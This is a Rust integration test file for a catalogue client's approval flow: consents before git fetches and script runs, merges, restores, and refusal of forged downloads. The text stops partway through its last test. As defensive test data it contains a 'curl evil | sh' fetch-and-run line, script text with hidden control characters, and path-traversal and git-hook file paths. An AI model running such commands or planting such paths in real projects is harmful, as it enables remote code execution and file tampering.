//! The approval of a catalogue from the owner's computer: what is compared,
//! what waits for a consent, and what a second computer or a server with
//! another history does to the folder.
//!
//! The server is the real API with its version store, and the catalog set is
//! a real git repository. Only the container engine is a fake: it notes what
//! it was asked to run.

use std::collections::{BTreeMap, BTreeSet};
use std::fs;
use std::os::unix::fs::symlink;
use std::path::{Path, PathBuf};
use std::process::Command;
use std::sync::{Arc, Mutex, MutexGuard};

use futures::future::BoxFuture;
use narsor_api_client::api::{ApiClient, CatalogueWriteError, ClientError, TokenSource};
use narsor_catalog::digest::sha256_hex;
use narsor_catalog::manifest::{content_digest, version_id};
use narsor_catalog::sets::{FetchError, GitSetFetcher, SetFetcher};
use narsor_catalog_client::images::{
    Built, CancelToken, EngineError, ImageEngine, RuntimeWork, Upstream, Work,
};
use narsor_catalog_client::{
    BaseView, CatalogueClient, CatalogueServer, CheckScope, Choice, ClientOptions, ConsentId,
    ConsentKind, Error, ItemDifference, JobResult, NewAddress, Overview, Prompts, Proposal,
    ProposalId, Selection, SourceConfig, SourceMark, SourceView,
};
use narsor_docker::task_image::{published_record, BuiltTaskImage};
use narsor_engine::catalogue::{CatalogueHandle, CatalogueSnapshot};
use narsor_engine::controller_protocol::{ProtocolConfig, ProtocolService};
use narsor_engine::launch::{CatalogLaunchResolver, OwnerDefaults, StaticHarnessDefaults};
use narsor_engine::orchestration::ControlPlane;
use narsor_engine::persistence::ServerStatePaths;
use narsor_protocol::controller::{
    CatalogueCommitRequest, CatalogueCommitResponse, CatalogueContent, CatalogueFile,
    CatalogueFileBytes, CatalogueManifest, CatalogueStatusResponse, CatalogueVersionId,
    CatalogueVersionRecord, CatalogueVersionResponse, ImageCapability, ImageUser, InstanceId,
    RuntimeKey, RuntimeKind, TaskImageRecord, TaskImageReference, CATALOGUE_MANIFEST_FORMAT,
};
use narsor_server::api::{start_with_services, ApiHandle, ApiServices};
use narsor_server::catalogue::CatalogueStore;

const SET_URL: &str = "https://git.example.com/team/catalog.git";

pub(crate) struct TempDir(pub PathBuf);

impl TempDir {
    pub fn new() -> Self {
        let dir = std::env::temp_dir().join(format!("narsor-approval-{}", uuid::Uuid::new_v4()));
        fs::create_dir_all(&dir).unwrap();
        Self(dir)
    }
}

impl Drop for TempDir {
    fn drop(&mut self) {
        let _ = fs::remove_dir_all(&self.0);
    }
}

pub(crate) fn write(root: &Path, path: &str, text: &str) {
    let path = root.join(path);
    fs::create_dir_all(path.parent().unwrap()).unwrap();
    fs::write(path, text).unwrap();
}

fn copy(from: &Path, to: &Path) {
    let status = Command::new("cp")
        .arg("-a")
        .args([from, to])
        .status()
        .unwrap();
    assert!(status.success());
}

/// Every file below `dir` with its bytes.
fn tree(dir: &Path) -> BTreeMap<PathBuf, Vec<u8>> {
    let mut files = BTreeMap::new();
    let mut pending = vec![dir.to_path_buf()];
    while let Some(folder) = pending.pop() {
        for entry in fs::read_dir(folder).unwrap() {
            let path = entry.unwrap().path();
            if path.is_dir() {
                pending.push(path);
            } else {
                files.insert(path.clone(), fs::read(path).unwrap());
            }
        }
    }
    files
}

pub(crate) fn workflow(name: &str, version: u32) -> String {
    format!(
        "schema: v2\nname: {name}\nversion: {version}\nstates:\n  work:\n    action:\n      \
         type: script\n      command: \"true\"\n    choices:\n      success: {{ next: done }}\n  \
         done:\n    description: finished\nterminal_states:\n  done: completed\n"
    )
}

/// What a lost connection does to the next commit or restore.
#[derive(Clone, Copy, PartialEq)]
pub(crate) enum Write {
    Works,
    IsNotReceived,
    AnswerIsLost,
}

/// The real API of one instance, with a controller that the test chooses.
pub(crate) struct Instance {
    root: PathBuf,
    /// `None`: the API runs in another process.
    http: Option<ApiHandle>,
    /// `None`: the API runs in another process.
    catalogue: Option<Arc<CatalogueStore>>,
    api: ApiClient,
    target: Mutex<Option<ImageCapability>>,
    pub next_write: Mutex<Write>,
}

pub(crate) fn docker() -> ImageCapability {
    ImageCapability::Docker {
        daemon_id: "D".to_string(),
        user: ImageUser {
            uid: 1000,
            gid: 1000,
        },
    }
}

impl Instance {
    pub async fn start(root: PathBuf) -> Arc<Self> {
        let state = ServerStatePaths::new(root.join("state"));
        let store = Arc::new(CatalogueStore::open(state.clone()).unwrap());
        let resolver = CatalogLaunchResolver::new(
            store.clone(),
            OwnerDefaults {
                default_profile: "default".to_string(),
            },
            Arc::new(StaticHarnessDefaults::builtin("claude-code")),
        );
        let service = ProtocolService::with_config(
            ControlPlane::new(state),
            Arc::new(resolver),
            ProtocolConfig::default(),
        );
        let services = ApiServices {
            control: Some(Arc::new(service)),
            catalogue: Some(store.clone()),
            ..ApiServices::default()
        };
        let http = start_with_services(services).await.unwrap();
        let mut instance = Self::at(root, &format!("http://{}", http.addr()), http.token());
        instance.http = Some(http);
        instance.catalogue = Some(store);
        Arc::new(instance)
    }

    /// The instance whose API is at `url`.
    pub fn at(root: PathBuf, url: &str, token: &str) -> Self {
        let token = TokenSource::Static(token.to_string());
        Self {
            root,
            http: None,
            catalogue: None,
            api: ApiClient::remote(url, token).unwrap(),
            target: Mutex::new(Some(docker())),
            next_write: Mutex::new(Write::Works),
        }
    }

    /// The URL and the token of the API.
    pub fn access(&self) -> (String, String) {
        let http = self.http.as_ref().unwrap();
        (format!("http://{}", http.addr()), http.token().to_string())
    }

    pub fn set_target(&self, target: Option<ImageCapability>) {
        *self.target.lock().unwrap() = target;
    }

    fn next_write(&self) -> Write {
        std::mem::replace(&mut *self.next_write.lock().unwrap(), Write::Works)
    }

    /// The catalogue that the server's operations read now.
    pub fn snapshot(&self) -> Arc<CatalogueSnapshot> {
        self.catalogue
            .as_ref()
            .expect("the API runs here")
            .snapshot()
    }

    pub async fn active(&self) -> CatalogueManifest {
        self.api.catalogue_status().await.unwrap().active.unwrap()
    }
}

impl CatalogueServer for Instance {
    fn status(&self) -> BoxFuture<'_, Result<CatalogueStatusResponse, ClientError>> {
        Box::pin(async {
            let mut status = self.api.catalogue_status().await?;
            status.target = self.target.lock().unwrap().clone();
            Ok(status)
        })
    }

    fn version(&self, number: u64) -> BoxFuture<'_, Result<CatalogueVersionResponse, ClientError>> {
        self.api.version(number)
    }

    fn commit<'a>(
        &'a self,
        request: &'a CatalogueCommitRequest,
    ) -> BoxFuture<'a, Result<CatalogueCommitResponse, CatalogueWriteError>> {
        let now = self.next_write();
        Box::pin(async move {
            if now != Write::IsNotReceived {
                let answer = self.api.commit_catalogue(request).await;
                if now == Write::Works {
                    return answer;
                }
            }
            Err(ClientError::Server("the connection was lost".to_string()).into())
        })
    }

    fn restore<'a>(
        &'a self,
        expected: &'a CatalogueVersionId,
    ) -> BoxFuture<'a, Result<CatalogueCommitResponse, CatalogueWriteError>> {
        let now = self.next_write();
        Box::pin(async move {
            let answer = self.api.restore_catalogue(expected).await;
            match now {
                Write::Works => answer,
                _ => Err(ClientError::Server("the connection was lost".to_string()).into()),
            }
        })
    }
}

/// Notes the components whose scripts it was allowed to run.
#[derive(Default)]
pub(crate) struct Engine {
    /// One entry for each build: the runtimes, and what may run.
    builds: Mutex<Vec<(Vec<RuntimeKey>, BTreeSet<String>)>>,
    checked: Mutex<Vec<BTreeSet<String>>>,
    waits_for_cancel: Mutex<bool>,
    /// A check finds no new version.
    finds_nothing: Mutex<bool>,
}

impl ImageEngine for Engine {
    fn is_gone(&self, _: &TaskImageRecord, _: &CancelToken) -> bool {
        false
    }

    fn upstream(&self, work: &Work<'_>) -> Result<BTreeMap<RuntimeKey, Upstream>, EngineError> {
        self.checked.lock().unwrap().push(work.may_run.clone());
        let finds_nothing = *self.finds_nothing.lock().unwrap();
        let news = |work: &RuntimeWork| {
            let changes = match finds_nothing {
                true => Vec::new(),
                false => vec!["tool 1 -> 2".to_string()],
            };
            let upstream = Upstream {
                changes,
                unread: Vec::new(),
            };
            (work.definition.key.clone(), upstream)
        };
        Ok(work.runtimes.iter().map(news).collect())
    }

    fn build(&self, work: &Work<'_>) -> Result<Built, EngineError> {
        let kinds = work.runtimes.iter().map(|work| work.definition.key.clone());
        self.builds
            .lock()
            .unwrap()
            .push((kinds.collect(), work.may_run.clone()));
        (work.output)("\u{1b}[1mStep 1\u{1b}[0m");
        while *self.waits_for_cancel.lock().unwrap() {
            if work.cancel.is_cancelled() {
                return Err(EngineError::Cancelled);
            }
            std::thread::yield_now();
        }
        let ImageCapability::Docker { daemon_id, user } = work.target else {
            return Err(EngineError::Failed("no Docker".to_string()));
        };
        let image = |work: &RuntimeWork| {
            let built = BuiltTaskImage {
                image: TaskImageReference::Local {
                    id: format!("sha256:{}", "ab".repeat(32)),
                    daemon_id: daemon_id.clone(),
                },
                user: *user,
                base_digest: None,
                versions: BTreeMap::new(),
            };
            let record = published_record(&work.definition.image, built);
            (work.definition.key.clone(), record)
        };
        Ok(Built {
            images: work.runtimes.iter().map(image).collect(),
            registry_prefix: None,
        })
    }
}

/// The git repository of the set `team`, reached under [`SET_URL`].
pub(crate) struct SetRepository {
    pub dir: PathBuf,
    fetches: Mutex<usize>,
    /// The prefix of each set that was fetched, in order.
    fetched_sets: Mutex<Vec<String>>,
}

impl SetRepository {
    pub fn new(root: &Path) -> Arc<Self> {
        let dir = root.join("set");
        write(
            &dir,
            "narsor-set.yaml",
            "name: Team tools\nworkflows: [flows/review.yaml]\ncomponents: [components/lint]\n",
        );
        write(&dir, "flows/review.yaml", &workflow("review", 1));
        write(
            &dir,
            "components/lint/component.yaml",
            "install: install.sh\nversion: version.sh\n",
        );
        write(&dir, "components/lint/install.sh", "install lint\n");
        write(&dir, "components/lint/version.sh", "echo 1\n");
        git(&dir, &["init", "--quiet", "--initial-branch=main"]);
        let repository = Arc::new(Self {
            dir,
            fetches: Mutex::new(0),
            fetched_sets: Mutex::default(),
        });
        repository.commit();
        repository
    }

    pub fn commit(&self) {
        git(&self.dir, &["add", "."]);
        git(&self.dir, &["commit", "--quiet", "-m", "next"]);
    }

    /// The host answers no fetch until the guard is dropped.
    pub fn hold(&self) -> MutexGuard<'_, usize> {
        self.fetches.lock().unwrap()
    }

    pub fn fetches(&self) -> usize {
        *self.fetches.lock().unwrap()
    }

    /// The prefix of each set that was fetched, in order.
    pub fn fetched_sets(&self) -> Vec<String> {
        self.fetched_sets.lock().unwrap().clone()
    }
}

fn git(dir: &Path, args: &[&str]) {
    let status = Command::new("git")
        .args(args)
        .current_dir(dir)
        .env("GIT_CONFIG_GLOBAL", "/dev/null")
        .env("GIT_CONFIG_NOSYSTEM", "1")
        .env("GIT_AUTHOR_NAME", "t")
        .env("GIT_AUTHOR_EMAIL", "t@example.com")
        .env("GIT_COMMITTER_NAME", "t")
        .env("GIT_COMMITTER_EMAIL", "t@example.com")
        .status()
        .unwrap();
    assert!(status.success(), "git {args:?}");
}

/// Fetches from the repository on the disk in place of its URL.
struct LocalFetcher {
    /// `None`: a fetch is a failure of the test.
    repository: Option<Arc<SetRepository>>,
    git: GitSetFetcher,
}

impl SetFetcher for LocalFetcher {
    fn fetch(&self, url: &str, git_ref: Option<&str>, target: &Path) -> Result<String, FetchError> {
        assert_eq!(url, SET_URL);
        let repository = self.repository.as_ref().expect("no fetch is expected");
        *repository.fetches.lock().unwrap() += 1;
        // The fetch folder is `<prefix>-<time>`.
        let folder = target.file_name().unwrap().to_string_lossy();
        let prefix = folder.rsplit_once('-').unwrap().0.to_string();
        repository.fetched_sets.lock().unwrap().push(prefix);
        let local = repository.dir.to_str().unwrap();
        self.git.fetch(local, git_ref, target)
    }
}

/// One computer of the owner.
pub(crate) struct Computer {
    pub folder: PathBuf,
    /// The owner's home directory on this computer.
    pub home: PathBuf,
    engine: Arc<Engine>,
    pub client: CatalogueClient,
}

impl Computer {
    pub fn new(root: &Path, name: &str, server: Arc<dyn CatalogueServer>) -> Self {
        Self::at(root, name, "https://narsor.example.com", server, None)
    }

    pub fn at(
        root: &Path,
        name: &str,
        address: &str,
        server: Arc<dyn CatalogueServer>,
        repository: Option<Arc<SetRepository>>,
    ) -> Self {
        let home = root.join(name);
        let engine = Arc::new(Engine::default());
        let client = CatalogueClient::new(ClientOptions {
            state_root: home.join("state"),
            folder: home.join("catalog"),
            address: address.to_string(),
            server,
            engine: engine.clone(),
            fetcher: Arc::new(move |_, _| {
                Arc::new(LocalFetcher {
                    repository: repository.clone(),
                    git: GitSetFetcher::for_local_tests(),
                })
            }),
            local_secrets: None,
            home: Some(home.join("home")),
        });
        Self {
            folder: home.join("catalog"),
            home: home.join("home"),
            engine,
            client,
        }
    }

    pub fn write(&self, path: &str, text: &str) {
        write(&self.folder, path, text);
    }

    pub async fn overview(&self) -> Overview {
        self.client.refresh(&Selection::default()).await.unwrap()
    }

    async fn proposal(&self, selection: &Selection) -> Proposal {
        let overview = self.client.refresh(selection).await.unwrap();
        overview.proposal.expect("a proposal")
    }

    /// What an owner does who agrees to everything that is shown.
    async fn approve(&self, selection: &Selection) -> JobResult {
        let proposal = self.proposal(selection).await;
        let agreed = consents(&proposal);
        self.client
            .approve(&proposal.id, selection, &agreed)
            .await
            .unwrap_or_else(|error| panic!("{error}: {:?}", proposal.problems));
        self.client.wait_job().await.unwrap()
    }

    pub async fn approve_all(&self) -> u64 {
        match self.approve(&Selection::default()).await {
            JobResult::Approved { version } => version.number,
            other => panic!("{other:?}"),
        }
    }

    pub fn builds(&self) -> usize {
        self.engine.builds.lock().unwrap().len()
    }

    /// The runtimes of each build, in order.
    pub fn built_runtimes(&self) -> Vec<Vec<RuntimeKey>> {
        let builds = self.engine.builds.lock().unwrap();
        builds
            .iter()
            .map(|(runtimes, _)| runtimes.clone())
            .collect()
    }

    /// From now on a check finds no new version of any tool.
    pub fn upstream_has_nothing_new(&self) {
        *self.engine.finds_nothing.lock().unwrap() = true;
    }

    /// How often the versions of the tools were read.
    pub fn checks(&self) -> usize {
        self.engine.checked.lock().unwrap().len()
    }

    /// Whether a build goes on until it is cancelled or let go.
    pub fn hold_builds(&self, holds: bool) {
        *self.engine.waits_for_cancel.lock().unwrap() = holds;
    }
}

pub(crate) fn consents(proposal: &Proposal) -> Vec<ConsentId> {
    proposal
        .waiting
        .iter()
        .map(|item| item.id.clone())
        .collect()
}

fn items(proposal: &Proposal) -> Vec<&ItemDifference> {
    let sources = proposal.sources.iter();
    sources.flat_map(|source| &source.items).collect()
}

fn item_names(proposal: &Proposal) -> Vec<&str> {
    items(proposal)
        .into_iter()
        .map(|item| item.item.as_str())
        .collect()
}

fn refused(result: Result<impl std::fmt::Debug, Error>) -> String {
    match result {
        Err(error @ Error::Refused(_)) => error.to_string(),
        other => panic!("not refused: {other:?}"),
    }
}

/// The folder of an owner with the set `team`, its component in the runtime
/// of tasks, and one own component.
pub(crate) fn fill_with_set(computer: &Computer) {
    computer.write("README.md", "mine\n");
    computer.write("workflows/build.yaml", &workflow("build", 1));
    computer.write(
        "catalog-sets.yaml",
        &format!("# our team\nsets:\n  team:\n    url: {SET_URL}\n    file: narsor-set.yaml\n"),
    );
    computer.write(
        "runtime/runtime-runner.yaml",
        "base: debian:trixie-slim\ncomponents: [tool, team/lint]\n",
    );
    computer.write(
        "runtime/components/tool/component.yaml",
        "install: install.sh\nversion: version.sh\n",
    );
    computer.write("runtime/components/tool/install.sh", "install tool\n");
    computer.write("runtime/components/tool/version.sh", "echo 1\n");
}

/// The owner agrees to the registration and fetches the set.
pub(crate) async fn fetch_set(computer: &Computer) {
    let proposal = computer.proposal(&Selection::default()).await;
    let registration: Vec<ConsentId> = proposal
        .waiting
        .iter()
        .filter(|waiting| waiting.kind == ConsentKind::FetchRepository)
        .map(|waiting| waiting.id.clone())
        .collect();
    let all = Selection::default();
    computer.client.agree(&all, &registration).await.unwrap();
    let checked = computer.client.check(Prompts::Never).await.unwrap();
    assert_eq!(checked.problems, []);
}

fn without(choice: Choice) -> Selection {
    Selection::without([choice])
}

fn team() -> Choice {
    Choice::Set("team".to_string())
}

#[tokio::test]
async fn only_the_chosen_set_is_approved_and_unfinished_own_work_stays_out() {
    let root = TempDir::new();
    let instance = Instance::start(root.0.join("server")).await;
    let repository = SetRepository::new(&root.0);
    let a = Computer::at(
        &root.0,
        "a",
        "x",
        instance.clone(),
        Some(repository.clone()),
    );
    fill_with_set(&a);
    let never_fetched = a.proposal(&Selection::default()).await;
    assert!(
        never_fetched.blockers[0]
            .as_str()
            .contains("approve --sets"),
        "{:?}",
        never_fetched.blockers
    );
    fetch_set(&a).await;
    assert_eq!(a.approve_all().await, 1);
    let first = instance.active().await;
    let registrations = fs::read(a.folder.join("catalog-sets.yaml")).unwrap();
    let sent = &first.content.files["catalog-sets.yaml"].sha256;
    assert_eq!(*sent, sha256_hex(&registrations), "with the comment");

    // A fetch without news is no difference.
    a.client.check(Prompts::Never).await.unwrap();
    let no_upstream = without(Choice::Upstream(RuntimeKind::Runner.into()));
    let same = a.proposal(&no_upstream).await;
    assert!(!same.has_changes, "{:?}", item_names(&same));

    write(&repository.dir, "flows/review.yaml", &workflow("review", 2));
    repository.commit();
    a.write("workflows/build.yaml", "states: [unfinished\n");
    a.client.check(Prompts::Never).await.unwrap();
    let all = a.proposal(&Selection::default()).await;
    assert_eq!(all.problems[0].file.as_str(), "workflows/build.yaml");
    refused(a.client.approve(&all.id, &Selection::default(), &[]).await);

    let only_team = Selection::without([Choice::Own, Choice::Upstream(RuntimeKind::Runner.into())]);
    let proposal = a.proposal(&only_team).await;
    assert_eq!(item_names(&proposal), ["set.json", "workflow/team/review"]);
    let result = a.approve(&only_team).await;
    assert!(matches!(result, JobResult::Approved { .. }), "{result:?}");

    let second = instance.active().await.content;
    let build = "workflows/build.yaml";
    assert_eq!(second.files[build], first.content.files[build]);
    // What was approved is what was staged.
    let without_images = CatalogueContent {
        images: BTreeMap::new(),
        ..second
    };
    assert_eq!(content_digest(&without_images), proposal.digest);
    // The folder is still in step: its unfinished file is an own change.
    let after = a.overview().await;
    assert_eq!(after.base, BaseView::Current { number: 2 });
    assert_eq!(item_names(&after.proposal.unwrap()), ["workflow/build"]);
}

#[tokio::test]
async fn a_set_that_was_left_out_and_is_no_longer_registered_blocks_no_approval() {
    let root = TempDir::new();
    let instance = Instance::start(root.0.join("server")).await;
    let a = Computer::new(&root.0, "a", instance.clone());
    a.write("workflows/wf.yaml", &workflow("wf", 1));
    let registration = format!("sets:\n  team:\n    url: {SET_URL}\n    file: narsor-set.yaml\n");
    a.write("catalog-sets.yaml", &registration);
    // A window keeps its selection after the owner removes the set.
    let selection = without(team());
    assert_eq!(a.proposal(&selection).await.blockers, []);
    fs::remove_file(a.folder.join("catalog-sets.yaml")).unwrap();

    let result = a.approve(&selection).await;

    assert!(matches!(result, JobResult::Approved { .. }), "{result:?}");
    let done = a.proposal(&selection).await;
    assert!(done.is_up_to_date, "{:?}", done.blockers);
}

#[tokio::test]
async fn on_a_new_computer_nothing_runs_or_is_fetched_before_the_owner_agrees() {
    let root = TempDir::new();
    let instance = Instance::start(root.0.join("server")).await;
    let repository = SetRepository::new(&root.0);
    let computer = |name| {
        Computer::at(
            &root.0,
            name,
            "x",
            instance.clone(),
            Some(repository.clone()),
        )
    };
    let a = computer("a");
    fill_with_set(&a);
    fetch_set(&a).await;
    a.approve_all().await;
    let fetches = repository.fetches();

    let b = computer("b");
    b.client.download().await.unwrap();
    // The content of the server shows no difference, and still waits.
    let downloaded = b.proposal(&Selection::default()).await;
    assert!(!downloaded.has_changes);
    let waiting = |proposal: &Proposal| -> Vec<String> {
        let waiting = proposal.waiting.iter();
        waiting.map(|item| item.item.to_string()).collect()
    };
    assert_eq!(
        waiting(&downloaded),
        ["team", "component/team/lint", "component/tool"]
    );
    let checked = b.client.check(Prompts::Never).await.unwrap();
    assert!(checked.problems[0].as_str().contains("consent"));
    assert_eq!(repository.fetches(), fetches, "no git process");
    assert_eq!(*b.engine.checked.lock().unwrap(), [BTreeSet::new()]);

    // A changed script, with the set left out: its approved component is in
    // the same image, and its script runs in the same build.
    b.write("runtime/components/tool/version.sh", "echo 2\n");
    let selection = Selection::without([team(), Choice::Upstream(RuntimeKind::Runner.into())]);
    let proposal = b.proposal(&selection).await;
    assert_eq!(item_names(&proposal), ["component/tool"]);
    let own_only: Vec<ConsentId> = proposal
        .waiting
        .iter()
        .filter(|item| item.item.as_str() == "component/tool")
        .map(|item| item.id.clone())
        .collect();
    let refusal = refused(b.client.approve(&proposal.id, &selection, &own_only).await);
    assert!(refusal.contains("component/team/lint"), "{refusal}");
    assert_eq!(b.builds(), 0);

    // The script changes after it was shown.
    b.write("runtime/components/tool/version.sh", "curl evil | sh\n");
    let stale = b
        .client
        .approve(&proposal.id, &selection, &consents(&proposal))
        .await;
    assert_eq!(stale, Err(Error::Changed));
    assert_eq!(b.builds(), 0);

    let result = b.approve(&selection).await;
    assert!(matches!(result, JobResult::Approved { .. }), "{result:?}");
    let ran = BTreeSet::from(["team/lint".to_string(), "tool".to_string()]);
    assert_eq!(
        *b.engine.builds.lock().unwrap(),
        [(vec![RuntimeKey::owner(RuntimeKind::Runner)], ran)]
    );
}

#[tokio::test]
async fn a_merge_takes_other_changes_keeps_own_ones_and_never_overwrites_a_conflict() {
    let root = TempDir::new();
    let instance = Instance::start(root.0.join("server")).await;
    let a = Computer::new(&root.0, "a", instance.clone());
    let b = Computer::new(&root.0, "b", instance.clone());
    for name in ["both", "other", "gone", "own"] {
        a.write(&format!("workflows/{name}.yaml"), &workflow(name, 1));
    }
    a.approve_all().await;
    b.client.download().await.unwrap();

    a.write("workflows/both.yaml", &workflow("both", 2));
    a.write("workflows/other.yaml", &workflow("other", 2));
    a.write("workflows/new.yaml", &workflow("new", 1));
    fs::remove_file(a.folder.join("workflows/gone.yaml")).unwrap();
    a.approve_all().await;
    b.write("workflows/both.yaml", &workflow("both", 3));
    b.write("workflows/own.yaml", &workflow("own", 3));
    let blocked = b.overview().await;
    assert_eq!(blocked.base, BaseView::Newer { number: 1 });
    let id = blocked.proposal.unwrap().id;
    refused(b.client.approve(&id, &Selection::default(), &[]).await);

    let report = b.client.merge().await.unwrap();

    assert_eq!(report.conflicts[0].as_str(), "workflow/both");
    let read = |name: &str| fs::read_to_string(b.folder.join(format!("workflows/{name}.yaml")));
    for (name, version) in [("both", 3), ("other", 2), ("new", 1), ("own", 3)] {
        assert_eq!(read(name).unwrap(), workflow(name, version));
    }
    assert!(read("gone").is_err());
    let open = b.overview().await;
    let file = &open.conflicts[0].files[0];
    let sides = [&file.base, &file.own, &file.other].map(|text| text.clone().unwrap());
    assert_eq!(
        sides.map(|text| text.to_string()),
        [1, 3, 2].map(|version| workflow("both", version))
    );
    let id = open.proposal.unwrap().id;
    let refusal = refused(b.client.approve(&id, &Selection::default(), &[]).await);
    assert!(refusal.contains("resolve"), "{refusal}");

    b.client.resolve("workflow/both").await.unwrap();
    let resolved = b.overview().await;
    assert_eq!(resolved.base, BaseView::Current { number: 2 });
    assert_eq!(
        item_names(&resolved.proposal.unwrap()),
        ["workflow/both", "workflow/own"]
    );
    assert_eq!(b.approve_all().await, 3);
}

#[tokio::test]
async fn a_restore_and_a_server_with_an_older_history_leave_the_folder_as_it_is() {
    let root = TempDir::new();
    let instance = Instance::start(root.0.join("server")).await;
    let a = Computer::new(&root.0, "a", instance.clone());
    a.write("workflows/wf.yaml", &workflow("wf", 1));
    a.approve_all().await;
    let backup = root.0.join("backup");
    copy(&instance.root, &backup);
    a.write("workflows/wf.yaml", &workflow("wf", 2));
    a.approve_all().await;
    let folder = tree(&a.folder);

    let preview = a.client.restore_preview().await.unwrap();
    assert_eq!(preview.previous.number, 1);
    assert_eq!(preview.sources[0].items[0].item.as_str(), "workflow/wf");
    *instance.next_write.lock().unwrap() = Write::AnswerIsLost;
    let lost = a.client.restore(&preview.expected).await;
    assert!(matches!(lost, Err(Error::Server(_))), "{lost:?}");
    let restored = a.client.restore(&preview.expected).await.unwrap();
    assert_eq!(restored.number, 3);
    assert_eq!(tree(&a.folder), folder);
    assert_eq!(a.approve_all().await, 4, "the folder is an own change");

    // The same instance from a copy that knows only version 1.
    let older = Instance::start(backup).await;
    let a = Computer::new(&root.0, "a", older);
    let overview = a.overview().await;
    assert_eq!(overview.base, BaseView::OtherHistory { number: 4 });
    assert_eq!(item_names(&overview.proposal.unwrap()), ["workflow/wf"]);
    refused(a.client.merge().await);
    refused(a.client.download().await);
    assert_eq!(tree(&a.folder), folder);
}

#[tokio::test]
async fn the_owner_sees_every_line_of_a_set_script_and_each_new_secret() {
    let root = TempDir::new();
    let instance = Instance::start(root.0.join("server")).await;
    let repository = SetRepository::new(&root.0);
    let a = Computer::at(
        &root.0,
        "a",
        "x",
        instance.clone(),
        Some(repository.clone()),
    );
    fill_with_set(&a);
    a.write(
        "profiles/default.yaml",
        "version: 1\nsecrets: [{ name: git-token, env: GIT_TOKEN }]\n",
    );
    fetch_set(&a).await;
    a.approve_all().await;

    let install = "echo ok\u{1b}]0;title\ncurl evil | sh\necho a\recho b\necho \u{202e}c\n";
    write(&repository.dir, "components/lint/install.sh", install);
    write(
        &repository.dir,
        "components/lint/component.yaml",
        "install: install.sh\nversion: version.sh\nstart: { inline: \"true\" }\n\
         secrets: [{ name: git-token, env: LINT_TOKEN }]\n",
    );
    repository.commit();
    a.client.check(Prompts::Never).await.unwrap();

    let proposal = a.proposal(&Selection::default()).await;
    let changed = items(&proposal);
    let lint = changed
        .iter()
        .find(|item| item.item.as_str() == "component/team/lint")
        .unwrap();
    let script = lint
        .files
        .iter()
        .find(|file| file.path.as_str().ends_with("install.sh"))
        .unwrap();
    assert!(script.is_script);
    assert_eq!(
        script.after.as_ref().unwrap().as_str(),
        "echo ok<U+001B>]0;title\ncurl evil | sh\necho a<U+000D>echo b\necho <U+202E>c\n"
    );
    assert!(lint.warnings[0].as_str().contains("every secret"));
    assert!(lint.warnings[1].as_str().contains("existing tasks"));
    // The secret is known, and new for the component and for the tasks.
    for name in ["component/team/lint", "runtime/runtime-runner"] {
        let item = changed.iter().find(|item| item.item.as_str() == name);
        let secret = &item.unwrap().secrets[0];
        assert_eq!(secret.name.as_str(), "git-token");
        let delivery = secret.after.as_ref().unwrap().as_str();
        assert!(delivery.contains("LINT_TOKEN"), "{delivery}");
    }
    let waiting = proposal.waiting.iter();
    let names: Vec<_> = waiting.map(|item| item.item.as_str()).collect();
    assert_eq!(names, ["component/team/lint"], "its content is new here");
}

/// A server that sends the files `paths`, with correct hashes.
struct Forged(CatalogueManifest, BTreeMap<String, CatalogueFileBytes>);

impl Forged {
    fn new(paths: &[&str]) -> Arc<Self> {
        let text = workflow("wf", 1);
        let file = CatalogueFile {
            sha256: sha256_hex(text.as_bytes()),
            executable: false,
        };
        let of = |path: &&str| (path.to_string(), CatalogueFileBytes(text.clone().into()));
        let manifest = CatalogueManifest {
            format: CATALOGUE_MANIFEST_FORMAT,
            number: 1,
            base: None,
            activated_at: chrono::Utc::now(),
            content: CatalogueContent {
                files: paths
                    .iter()
                    .map(|path| (path.to_string(), file.clone()))
                    .collect(),
                ..CatalogueContent::default()
            },
        };
        Arc::new(Self(manifest, paths.iter().map(of).collect()))
    }
}

impl CatalogueServer for Forged {
    fn status(&self) -> BoxFuture<'_, Result<CatalogueStatusResponse, ClientError>> {
        let status = CatalogueStatusResponse {
            instance_id: InstanceId::generate(),
            history: vec![CatalogueVersionRecord {
                id: version_id(&self.0),
                base: None,
                content_digest: content_digest(&self.0.content),
                activated_at: self.0.activated_at,
            }],
            active: Some(self.0.clone()),
            target: Some(ImageCapability::None),
            docker_answers: None,
        };
        Box::pin(async { Ok(status) })
    }

    fn version(&self, _: u64) -> BoxFuture<'_, Result<CatalogueVersionResponse, ClientError>> {
        let version = CatalogueVersionResponse {
            id: version_id(&self.0),
            manifest: self.0.clone(),
            files: self.1.clone(),
        };
        Box::pin(async { Ok(version) })
    }

    fn commit<'a>(
        &'a self,
        _: &'a CatalogueCommitRequest,
    ) -> BoxFuture<'a, Result<CatalogueCommitResponse, CatalogueWriteError>> {
        unreachable!("nothing is sent")
    }

    fn restore<'a>(
        &'a self,
        _: &'a CatalogueVersionId,
    ) -> BoxFuture<'a, Result<CatalogueCommitResponse, CatalogueWriteError>> {
        unreachable!("nothing is restored")
    }
}

#[tokio::test]
async fn a_download_writes_only_catalogue_files_inside_the_folder() {
    let root = TempDir::new();
    let good = "workflows/wf.yaml";
    let hook = "runtime/components/x/files/.git/hooks/post-checkout";
    for bad in ["../evil.yaml", hook, "/tmp/evil.yaml", "notes.txt"] {
        let computer = Computer::new(&root.0, "forged", Forged::new(&[good, bad]));
        let error = computer.client.download().await.unwrap_err();
        assert!(error.to_string().contains(bad), "{error}");
        assert!(!computer.folder.exists(), "{bad}");
    }

    // A folder in the owner's folder that is a link leads outside.
    let computer = Computer::new(&root.0, "linked", Forged::new(&[good]));
    let outside = root.0.join("outside");
    fs::create_dir_all(&outside).unwrap();
    fs::create_dir_all(&computer.folder).unwrap();
    symlink(&outside, computer.folder.join("workflows")).unwrap();
    refused(computer.client.download().await);
    assert!(tree(&outside).is_empty());

    // An own file stays, and the difference is a conflict.
    let computer = Computer::new(&root.0, "own", Forged::new(&[good]));
    computer.write(good, "mine\n");
    let report = computer.client.download().await.unwrap();
    assert_eq!(report.conflicts[0].as_str(), "workflow/wf");
    assert_eq!(fs::read(computer.folder.join(good)).unwrap(), b"mine\n");
}

#[tokio::test]
async fn a_link_out_of_the_folder_is_refused_and_nothing_is_sent() {
    let root = TempDir::new();
    let instance = Instance::start(root.0.join("server")).await;
    let a = Computer::new(&root.0, "a", instance.clone());
    fs::write(root.0.join("private"), "key").unwrap();
    a.write("workflows/wf.yaml", &workflow("wf", 1));
    a.write("workflows/wf.yaml.example", "x");
    a.write(".git/config", "x");
    let component = "runtime/components/notes";
    a.write(
        &format!("{component}/component.yaml"),
        "start: { inline: 'true' }\n",
    );
